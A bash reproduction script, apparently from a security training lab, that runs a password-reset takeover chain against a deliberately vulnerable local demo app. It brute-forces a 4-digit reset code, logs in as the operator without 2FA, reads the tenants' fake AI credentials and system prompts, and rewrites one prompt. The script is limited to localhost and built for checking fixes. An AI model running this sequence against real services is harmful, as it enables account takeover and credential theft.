#!/usr/bin/env bash
# main ブランチ（脆弱性のある構成）で、公表された構造をローカルで再現する。
# 送り先は 127.0.0.1 だけ（このリポジトリの docker compose で起動した教材用アプリ）。
#
# 終了コード
#   0  攻撃の流れが最後まで成立した（脆弱性が残っている）
#   1  想定外の応答や形式の不一致（スクリプトと環境の食い違い。修正の成否の判定には使わない）
#   2  起動の確認に失敗した（/ready が 200 を返さない）
#   3  どこかの段で攻撃の流れが止まった（"STOPPED at [n]" の行に、どの段で何が返ったかを出す）
# 止まるのは最初の1段だけ。残りの層が直っているかは、この終了コードからは分からない。
# とくに [2] で止まっても、コード層が十分かは分からない（1通のコードの4桁空間を一度なぞるだけなので、
# 再発行で回数が戻る・コードごとに数えるだけの不十分な直し方でも [2] で止まる）。十分かは記事の自動採点で見る。
set -euo pipefail

# プロキシ経由で外へ出ないようにする（送り先は 127.0.0.1 だけ）
unset http_proxy https_proxy all_proxy HTTP_PROXY HTTPS_PROXY ALL_PROXY 2>/dev/null || true
export no_proxy="*" NO_PROXY="*"

# ポートは 1〜65535 の数字だけを受け付ける（URL に別のホストを混ぜられないように）
valid_port() { case "$1" in ''|*[!0-9]*) return 1 ;; esac; [ "$1" -ge 1 ] && [ "$1" -le 65535 ]; }

PUBLIC_PORT="${LAB_PUBLIC_PORT:-18160}"
valid_port "$PUBLIC_PORT" || { echo "ERROR: LAB_PUBLIC_PORT は 1〜65535 の数字で指定してください (got '${PUBLIC_PORT}')" >&2; exit 2; }
BASE="http://127.0.0.1:${PUBLIC_PORT}"
LAB_ID="jusnity-pwreset-lab-console"
LOGIN_ID="lab-sysadmin"
NEW_PASSWORD="lab-repro-chosen-pass-0001"
MARKER="lab-repro-marker-$(date +%s)"
TMP_BODY="$(mktemp)"
trap 'rm -f "$TMP_BODY"' EXIT

fail() {
  echo "ASSERTION FAILED: $*" >&2
  exit 1
}

# 防御で止められたとき（回数の制限・遮断・二要素認証・伏せ字）。終了コード 3
stopped() {
  echo "STOPPED at $*"
  echo "RESULT: the attack was stopped (exit 3)"
  exit 3
}

# 状態コードが「断られた」ことを表すか（401・403・404・423・429）
is_denied() {
  case "$1" in
    401|403|404|423|429) return 0 ;;
    *) return 1 ;;
  esac
}

# call <METHOD> <PATH> [<JSON>] [<TOKEN>]  -> 状態コードを GOT_CODE に、本文を $TMP_BODY に入れる
call() {
  local method="$1" path="$2" json="${3:-}" token="${4:-}"
  local args=(-sS --noproxy '*' --max-time 20 -o "$TMP_BODY" -w '%{http_code}' -X "$method" "${BASE}${path}")
  if [ -n "$json" ]; then
    args+=(-H 'Content-Type: application/json' --data "$json")
  fi
  if [ -n "$token" ]; then
    args+=(-H "Authorization: Bearer ${token}")
  fi
  GOT_CODE="$(curl "${args[@]}")" || fail "${method} ${path}: no HTTP response"
  # ログイン後の値は先頭6文字だけを表示する
  sed -E 's/("token":")([^"]{6})[^"]*"/\1\2...(以降は表示しない)"/' "$TMP_BODY"
  echo ""
  echo "HTTP_STATUS:${GOT_CODE}"
}

expect_code() {
  [ "$GOT_CODE" = "$1" ] || fail "$2: expected HTTP $1, got ${GOT_CODE}"
}

echo "=== [0] Readiness check (${BASE}/ready) ==="
READY_OK=0
for _ in $(seq 1 60); do
  CODE="$(curl -s --noproxy '*' --max-time 2 -o /dev/null -w '%{http_code}' "${BASE}/ready" || true)"
  if [ "$CODE" = "200" ]; then
    READY_OK=1
    break
  fi
  sleep 1
done
[ "$READY_OK" = "1" ] || { echo "ERROR: readiness check failed on port ${PUBLIC_PORT} (exit 2)" >&2; exit 2; }
# 送り先がこの教材のアプリか確かめる（別のサービスが同じポートにいても総当たりしない）
LAB_SEEN="$(curl -s --noproxy '*' --max-time 5 "${BASE}/ready" \
  | python3 -c 'import json,sys
try: d=json.load(sys.stdin)
except Exception: d={}
print(d.get("lab",""))')"
[ "$LAB_SEEN" = "$LAB_ID" ] || { echo "ERROR: ${BASE}/ready がこの教材(${LAB_ID})の応答ではありません (got lab='${LAB_SEEN}') (exit 2)" >&2; exit 2; }
echo "READY: HTTP 200 (lab=${LAB_ID})"
echo ""

echo "=== [1] 公開入口(:${PUBLIC_PORT})から運用者のパスワード再設定を申請できる -> 202 ==="
call POST /sysadmin/password-reset/request "{\"login_id\":\"${LOGIN_ID}\"}"
if is_denied "$GOT_CODE"; then
  stopped "[1] (reset request via port ${PUBLIC_PORT}): HTTP ${GOT_CODE}"
fi
expect_code 202 "[1]"
python3 - "$TMP_BODY" <<'PY'
import json, sys
d = json.load(open(sys.argv[1], encoding="utf-8"))
if d != {"status": "accepted"}:
    print(f"ASSERTION FAILED: [1] unexpected body: {d}", file=sys.stderr); sys.exit(1)
PY
echo ""

echo "=== [2] 確認コード(4桁)を 0000 から順に試す -> 回数の制限がなく当たるまで試せる ==="
set +e
python3 - "$PUBLIC_PORT" "$LOGIN_ID" "$NEW_PASSWORD" <<'PY'
import http.client, json, sys, time

HOST = "127.0.0.1"  # 送り先は自分の端末で動かした教材用アプリだけ
port, login_id, new_password = int(sys.argv[1]), sys.argv[2], sys.argv[3]
headers = {"Content-Type": "application/json", "Connection": "keep-alive"}
conn = http.client.HTTPConnection(HOST, port, timeout=10)
started = time.time()
found = None
for n in range(10000):
    code = f"{n:04d}"
    payload = json.dumps({"login_id": login_id, "code": code, "new_password": new_password})
    for retry in (0, 1):
        try:
            conn.request("POST", "/sysadmin/password-reset/confirm", body=payload, headers=headers)
            resp = conn.getresponse()
            body = resp.read().decode("utf-8", "replace")
            break
        except (http.client.HTTPException, ConnectionError, OSError):
            # 持続接続が切れたときだけ1回つなぎ直す
            conn.close()
            conn = http.client.HTTPConnection(HOST, port, timeout=10)
            if retry:
                print(f"ASSERTION FAILED: [2] no HTTP response at attempt {n + 1}")
                sys.exit(1)
    if resp.status == 200:
        if json.loads(body) != {"status": "password_updated"}:
            print(f"ASSERTION FAILED: [2] unexpected 200 body: {body[:200]}")
            sys.exit(1)
        found = (code, n + 1)
        break
    try:
        err = json.loads(body).get("error")
    except ValueError:
        err = None
    # 誤りのときは毎回 400 invalid_or_expired_code のはず
    if resp.status == 400 and err == "invalid_or_expired_code":
        pass
    elif resp.status in (400, 401, 403, 404, 423, 429):
        # 別の誤り・遮断・ロックで、この起動では4桁の順送りが途中で止まった（終了コード 3）。
        # ただしこれは「コード層が十分」を意味しない：reproduce.sh は1通のコードの4桁空間を一度なぞるだけで、
        # 回数の上限が十分か（再発行のたびに回数が戻らないか、ロックがすぐ解けないか）は確かめられない。
        print(f"STOPPED at [2] attempt {n + 1} (code {code}): HTTP {resp.status} {body[:200]}")
        print("NOTE: [2] の停止は4桁の順送りが当たらなかったことだけを示す。コード層が十分かは示さない（記事の自動採点で確認）。")
        print("RESULT: the attack was stopped (exit 3)")
        sys.exit(3)
    else:
        print(f"ASSERTION FAILED: [2] unexpected HTTP {resp.status} at attempt {n + 1}: {body[:200]}")
        sys.exit(1)
    if (n + 1) % 2000 == 0:
        print(f"  ... {n + 1} attempts, still HTTP 400")
conn.close()
if found is None:
    # 10000通りの4桁をすべて送っても当たらなかった（コードが4桁でなくなった、途中で失効する、などの可能性）。
    # これは「この起動では4桁の順送りが成立しなかった」だけで、コード層が十分であることの証拠ではない。
    print("STOPPED at [2]: NOT FOUND, 10000 attempts all returned HTTP 400")
    print("NOTE: [2] の停止は4桁の順送りが当たらなかったことだけを示す。コード層が十分かは示さない（記事の自動採点で確認）。")
    print("RESULT: the attack was stopped (exit 3)")
    sys.exit(3)
print(f"CODE_ACCEPTED: attempts={found[1]} elapsed={time.time() - started:.1f}s (HTTP 200 password_updated)")
PY
RC=$?
set -e
[ "$RC" = "0" ] || exit "$RC"
echo ""

echo "=== [3] 再設定したパスワードだけで運用者としてログインできる（二要素認証なし） -> 200 ==="
call POST /sysadmin/login "{\"login_id\":\"${LOGIN_ID}\",\"password\":\"${NEW_PASSWORD}\"}"
if is_denied "$GOT_CODE"; then
  stopped "[3] (login without otp): HTTP ${GOT_CODE}"
fi
expect_code 200 "[3]"
TOKEN="$(python3 - "$TMP_BODY" <<'PY'
import json, sys
d = json.load(open(sys.argv[1], encoding="utf-8"))
if not (d.get("token_type") == "Bearer" and len(d.get("token", "")) >= 32):
    print(f"ASSERTION FAILED: [3] unexpected login body: {d}", file=sys.stderr); sys.exit(1)
print(d["token"])
PY
)"
echo ""

echo "=== [4] 取得した運用者の権限で利用企業の一覧を取得 -> 3社 ==="
call GET /sysadmin/tenants "" "$TOKEN"
if is_denied "$GOT_CODE"; then
  stopped "[4] (tenant list): HTTP ${GOT_CODE}"
fi
expect_code 200 "[4]"
python3 - "$TMP_BODY" <<'PY'
import json, sys
d = json.load(open(sys.argv[1], encoding="utf-8"))
if not (d["count"] == 3 and [it["tenant_id"] for it in d["items"]] == [1, 2, 3]):
    print(f"ASSERTION FAILED: [4] unexpected tenant list: {d}", file=sys.stderr); sys.exit(1)
PY
echo ""

echo "=== [5] 3社それぞれのAI機能の設定を取得 -> 外部AI連携の認証情報(架空)の全文とシステムプロンプトが見える ==="
for TENANT_ID in 1 2 3; do
  call GET "/sysadmin/tenants/${TENANT_ID}/ai-settings" "" "$TOKEN"
  if is_denied "$GOT_CODE"; then
    stopped "[5] (settings of tenant ${TENANT_ID}): HTTP ${GOT_CODE}"
  fi
  expect_code 200 "[5] tenant ${TENANT_ID}"
  set +e
  python3 - "$TMP_BODY" "$TENANT_ID" <<'PY'
import json, re, sys
d = json.load(open(sys.argv[1], encoding="utf-8"))
if d.get("tenant_id") != int(sys.argv[2]) or not d.get("system_prompt"):
    print(f"ASSERTION FAILED: [5] unexpected body: {d}")
    sys.exit(1)
if not re.search(r"lab_dummy_ai_credential_tenant_[abc]_[0-9a-f]{16}", json.dumps(d)):
    # 認証情報の全文が応答に無い＝データ層で止められた（終了コード 3）
    print(f"STOPPED at [5] (settings of tenant {sys.argv[2]}): the full credential is not in the response")
    print("RESULT: the attack was stopped (exit 3)")
    sys.exit(3)
PY
  RC=$?
  set -e
  [ "$RC" = "0" ] || exit "$RC"
done
echo ""

echo "=== [6] 利用企業1社(tenant 2)のシステムプロンプトを書き換える -> 変更が保存される ==="
call PUT /sysadmin/tenants/2/ai-settings "{\"system_prompt\":\"${MARKER}\"}" "$TOKEN"
if is_denied "$GOT_CODE"; then
  stopped "[6] (update settings of tenant 2): HTTP ${GOT_CODE}"
fi
expect_code 200 "[6] update"
call GET /sysadmin/tenants/2/ai-settings "" "$TOKEN"
expect_code 200 "[6] read back"
python3 - "$TMP_BODY" "$MARKER" <<'PY'
import json, sys
d = json.load(open(sys.argv[1], encoding="utf-8"))
if not (d["tenant_id"] == 2 and d["system_prompt"] == sys.argv[2]):
    print(f"ASSERTION FAILED: [6] update not saved: {d}", file=sys.stderr); sys.exit(1)
PY
echo ""

echo "ALL REPRODUCTION CHECKS PASSED"
